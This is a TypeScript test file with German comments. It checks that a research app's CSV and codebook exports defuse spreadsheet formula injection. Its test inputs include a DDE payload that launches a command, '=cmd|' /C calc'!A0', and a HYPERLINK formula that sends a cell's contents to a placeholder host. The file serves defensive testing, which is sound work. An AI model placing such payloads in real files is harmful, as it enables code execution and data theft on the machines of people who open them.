// CSV-Exporte neutralisieren Formeln (CWE-1236). Excel wertet Zellen, die mit
// = + - @ (oder Tab/CR) beginnen, beim Öffnen als Formel aus – auch in Anführungszeichen.
import { toCsv, parseCsv } from '../src/model/csv';
import { segmentsCsv, codebookCsv } from '../src/io/exportCodebook';
import { addCode, addDocument, createEmptyProject } from '../src/model/projectOps';
import { addSegment } from '../src/model/segments';

const DANGEROUS = /^[=+\-@\t\r]/;
/** Zellen so, wie Excel sie sieht (ohne Entfernen des Formelschutzes beim Einlesen) */
const rawCells = (csv: string) =>
  csv
    .replace(/^\uFEFF/, '')
    .split('\r\n')
    .map((line) => (line.match(/("(?:[^"]|"")*"|[^;]*)(?:;|$)/g) ?? []).map((c) => c.replace(/;$/, '').replace(/^"|"$/g, '').replace(/""/g, '"')));

describe('CSV-Formelschutz', () => {
  it('toCsv entschärft Zellen, die mit = + - @ Tab oder CR beginnen', () => {
    const cells = ['=HYPERLINK("https://example.invalid/?d="&B2;"Mehr")', '+49 30 1234', '-also ich meine', '@SUMME(A1)', '\t=1+1', '\r=1+1'];
    const csv = toCsv([cells]);
    for (const c of rawCells(csv)[0]) expect(c).not.toMatch(DANGEROUS);
    // eigene Exporte lassen sich unverändert wieder einlesen
    expect(parseCsv(csv, ';')[0]).toEqual(cells);
    // Zahlen bleiben Zahlen, harmlose Texte unverändert
    expect(toCsv([[-3, '-0,25', '12%', 'normaler Text']]).slice(1)).toBe('-3;"-0,25";12%;normaler Text');
  });

  it('Segment-Export: Segmenttext, Kommentar, Code- und Dokumentname aus fremder Quelle', () => {
    const p = createEmptyProject('P');
    const d = addDocument(p, '=cmd|\' /C calc\'!A0', '- Ja, genau so war das.\nZweiter Absatz');
    const c = addCode(p, { name: '@Belastung', parentId: null });
    addSegment(p.segments, d.id, c.id, 0, 23, '=HYPERLINK("https://example.invalid")');
    const data = rawCells(segmentsCsv(p, Object.values(p.segments)))[1];
    for (const cell of data) expect(cell).not.toMatch(DANGEROUS);
  });

  it('Codebuch-CSV: Codename und Definition', () => {
    const p = createEmptyProject('P');
    const c = addCode(p, { name: '=1+1', parentId: null });
    p.codes[c.id].description = '-Stress im Beruf';
    const csv = codebookCsv(p);
    for (const cell of rawCells(csv)[1]) expect(cell).not.toMatch(DANGEROUS);
    expect(parseCsv(csv, ';')[1]).toContain('=1+1');
  });
});
